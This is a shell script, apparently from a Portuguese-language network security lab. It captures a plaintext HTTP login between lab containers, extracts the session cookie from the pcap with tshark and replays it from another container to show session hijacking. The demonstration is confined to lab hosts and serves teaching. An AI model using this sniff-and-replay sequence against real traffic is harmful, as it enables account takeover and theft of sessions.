#!/bin/sh
# Módulo 1: captura um login por HTTP e mostra o que vaza (cenário inseguro)
# o terminal mostra só o resumo; o tráfego fica em evidencias/m1-login-http.pcap (Wireshark)
# e a análise completa em evidencias/m1-login-http-analise.txt
set -e
. scripts/comum.sh
NOME=m1-login-http
UA="-A 'Mozilla/5.0 (cliente-comum)'"
COD="-s -o /dev/null -w '%{http_code}\n'"

echo "M1 - login por HTTP, cenário $cenario"
[ "$cenario" = inseguro ] || echo "aviso: o M1 é para o cenário inseguro (make inseguro)"

passo "cliente-comum faz login em http://web.lab (captura no firewall, porta 80)"
inicia_captura $NOME clientes tcp port 80
set -- $(cli "rm -f /tmp/c; curl $COD -c /tmp/c $UA -d '$LOGIN' http://web.lab/login
              curl $COD -b /tmp/c $UA http://web.lab/area-protegida")
para_captura
codigo "POST /login (alice)" "$1" 303
codigo "GET /area-protegida com o cookie" "$2" 200

passo "o que dá para ler na captura (completo em evidencias/$NOME-analise.txt)"
$CAP/analisar_http.sh -c /evidencias/$NOME.pcap > evidencias/$NOME-analise.txt
$CAP/analisar_http.sh /evidencias/$NOME.pcap | sed 's/^/            /'

passo "cliente-admin usa o cookie capturado (sequestro de sessão)"
cookie=$($DC exec -T captura tshark -r /evidencias/$NOME.pcap -Y http.set_cookie -T fields -e http.set_cookie 2>/dev/null | head -1 | cut -d';' -f1)
info "cookie tirado do .pcap: ${cookie:-nenhum}"
c=$($DC exec -T cliente-admin curl -s -o /dev/null -w '%{http_code}' -H "Cookie: $cookie" http://web.lab/area-protegida)
codigo "GET /area-protegida pelo cliente-admin, sem senha" "$c" 200

resumo M1
